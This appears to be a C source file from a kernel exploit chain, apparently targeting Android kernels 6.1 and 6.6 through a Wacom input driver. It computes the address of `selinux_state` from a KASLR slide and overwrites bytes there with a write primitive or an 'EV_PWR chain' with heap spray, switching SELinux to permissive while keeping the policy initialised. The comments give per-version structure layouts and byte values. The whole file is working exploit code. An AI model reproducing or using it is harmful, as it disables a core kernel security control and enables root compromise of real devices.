/*
 * SELinux permissive window.
 *
 * The window shape is per target.  On 6.1 one zero word ending exactly on
 * `selinux_state.enforcing` (state - 7) clears `enforcing`; `checkreqprot`
 * (+1) and `initialized` (+2) are outside that store, so `initialized`
 * remains 1 and a later policy load still resolves domains.
 *
 * On 6.6 `checkreqprot` is gone and `initialized` follows `enforcing`
 * directly.  More importantly, security_sid_to_context_core() tests bit 0
 * of `initialized`, not merely nonzero, so the old switch word's 0x0e is
 * still "policy not loaded".  The EV_PWR chain writes
 * 16 00 01 00 00 00 00 00 at state-1: enforcing=0, initialized=1
 * (the exact bool value), and the leading 0x16 lands in the padding byte
 * after a 4-byte spinlock.  BTF:
 *
 *   6.1  +0 enforcing, +1 checkreqprot, +2 initialized, +3.. policycap[]
 *   6.6  +0 enforcing, +1 initialized, +2.. policycap[]
 *
 * Enforcing is restored from userspace after ksud finishes.
 */
#include "wacom.h"

int selinux_window_target(unsigned long long slide, unsigned long long *out)
{
    unsigned long long state = SYM_SELINUX_STATE + slide;
    unsigned long long target = state - SELINUX_WINDOW_BACK;

    if (!is_writable(target, slide)) {
        wlog("[!] selinux: %#llx outside .data/.bss (link %#llx)\n",
             target, target - slide);
        return -1;
    }
    *out = target;
    return 0;
}

/*
 * Open the permissive window.  The 6.6 target uses the EV_PWR chain because
 * the switch primitive's fixed word cannot make initialized odd; the 6.1
 * targets keep the proven zero-word store.
 */
int selinux_window_store(unsigned long long slide, int spray)
{
    unsigned long long target;

    if (selinux_window_target(slide, &target) != 0)
        return -1;
#if SELINUX_WINDOW_VIA_CHAIN
    if (chain_store_word(target, SELINUX_WINDOW_CODE, 0, slide, spray) != 0) {
        wlog("[!] selinux: chain store failed at %#llx\n", target);
        return -1;
    }
#else
    if (write_store_retry(target, SELINUX_WINDOW_SYN_ZERO, spray, "selinux") != 0)
        return -1;
#endif
    wlog("[+] selinux: permissive window open at %#llx\n", target);
    return 0;
}
